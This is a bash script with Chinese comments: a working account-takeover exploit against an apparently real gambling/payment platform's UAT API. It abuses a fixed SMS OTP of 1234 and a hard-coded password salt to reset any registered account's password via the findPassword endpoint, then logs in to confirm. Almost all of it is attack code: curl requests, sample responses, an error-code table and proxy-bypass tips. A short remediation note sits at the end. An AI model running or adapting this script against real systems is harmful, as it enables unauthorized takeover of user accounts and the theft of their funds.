#!/usr/bin/env bash
# pocketcoins 多环境网关 uat 固定 OTP(1234) -> findPassword 零凭据改密接管
# 用法: ./pocketcoins_uat_otp1234_takeover.sh <host> <account> <new_password_plain>
set -u
HOST=${1:-uat-casino-api.pocketcoins.co}
ACC=${2:-254711122288}
NEWPWD=${3:-'NewPass!234'}

# 前端硬编码的密码 salt（不同产品/环境可能不同，从 H5 bundle / APK 里取）
SALT='E6AgEAAkEAno2nAMc3b'
# 密码 = md5(明文 + salt)
HASH=$(printf '%s%s' "$NEWPWD" "$SALT" | md5sum | awk '{print $1}')

CURL="curl -sk --noproxy * -H Content-Type:application/json"
UA='Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120.0 Mobile Safari/537.36'

echo "[1] 触发发码（data 为冷却秒，不是 OTP；响应头/体均不回显验证码）"
$CURL -A "$UA" -X POST "https://$HOST/api/payments/sms/code" \
  -d "{\"account\":\"$ACC\",\"verityCodeType\":2}"; echo

echo "[2] 用固定 OTP 1234 换一次性 codeReference（UUID）"
RESP=$($CURL -A "$UA" -X POST "https://$HOST/api/center/checkCode" \
  -d "{\"account\":\"$ACC\",\"code\":\"1234\",\"verityCodeType\":2}")
echo "$RESP"
REF=$(printf '%s' "$RESP" | sed -n 's/.*"data":"\([^"]*\)".*/\1/p')
[ -z "$REF" ] && { echo "[-] 未取到 codeReference：1005=号码未注册 / 1004=非 uat 或码不是 1234"; exit 1; }
echo "[+] codeReference=$REF"

echo "[3] findPassword 提交 codeReference + md5(新明文+salt) 改密"
$CURL -A "$UA" -X POST "https://$HOST/api/center/findPassword" \
  -d "{\"account\":\"$ACC\",\"codeReference\":\"$REF\",\"password\":\"$HASH\"}"; echo

echo "[4] 用新密码登录验证接管"
$CURL -A "$UA" -X POST "https://$HOST/api/center/login" \
  -d "{\"account\":\"$ACC\",\"device\":{\"udid\":\"resetchk9203\"},\"password\":\"$HASH\",\"platform\":3,\"channel\":\"KSWVVSYS\"}"; echo

echo "[5] 语义对照：同一 reference 二次提交应得 1011 Verification code expired."
$CURL -A "$UA" -X POST "https://$HOST/api/center/findPassword" \
  -d "{\"account\":\"$ACC\",\"codeReference\":\"$REF\",\"password\":\"$HASH\"}"; echo

# ---------------------------------------------------------------------------
# 手工逐步（等价 curl）
# [1] POST /api/payments/sms/code
#     {"account":"254711122288","verityCodeType":2}
#     -> 200 {"result":1,"info":null,"data":"35","arrs":null,"success":true}
# [2] POST /api/center/checkCode
#     {"account":"254711122288","code":"1234","verityCodeType":2}
#     -> 200 {"result":1,"data":"<UUID>","success":true}
#     对照错误码 0000/8888/1111/6666/4321/2580/9999 -> 全部
#     {"result":1004,"info":"Invalid verification code."}  （说明是固定 1234，非任意码放行）
# [3] POST /api/center/findPassword
#     {"account":"254711122288","codeReference":"<UUID>",
#      "password":"<md5(新明文+'E6AgEAAkEAno2nAMc3b')>"}
#     -> 200 {"result":1,"info":null,"data":null,"success":true}
# [4] POST /api/center/login
#     {"account":"254711122288","device":{"udid":"resetchk9203"},
#      "password":"<同一 md5>","platform":3,"channel":"KSWVVSYS"}
#     -> 200 {"result":1,"data":{"token":"...","userId":"23181045",...}}
# [5] 重放 [3] -> {"result":1011,"info":"Verification code expired."}
#     语义边界（实测）：reference 一次性；与账号绑定（A 的 reference 投给 B -> 1011）；
#     与 verityCodeType 场景绑定（vt1 reference 提交 findPassword -> 1011）。
#
# 判读表：
#   result=1                -> 成功
#   result=1005             -> 该号码未注册（先用 nootp/register 自建或换号）
#   result=1004             -> 验证码错：确认是否 uat（生产是真随机码）/ 是否 1234
#   result=1011             -> reference 已用、过期、跨账号或跨场景
#   拿到代理页/非 JSON -> 执行机有系统代理，必须 --noproxy '*'（requests: trust_env=False）
#
# 影响边界：仅 uat（生产同名域对未注册号回 1005、错码回 1004，账号与 token 与 uat 隔离）。
# 处置建议（修复侧）：uat/dev/cert 不下发固定 OTP；checkCode 引入失败次数与频率限制；
# findPassword 增加原密码或二次校验；各环境 OTP 随机化并统一走同一校验实现。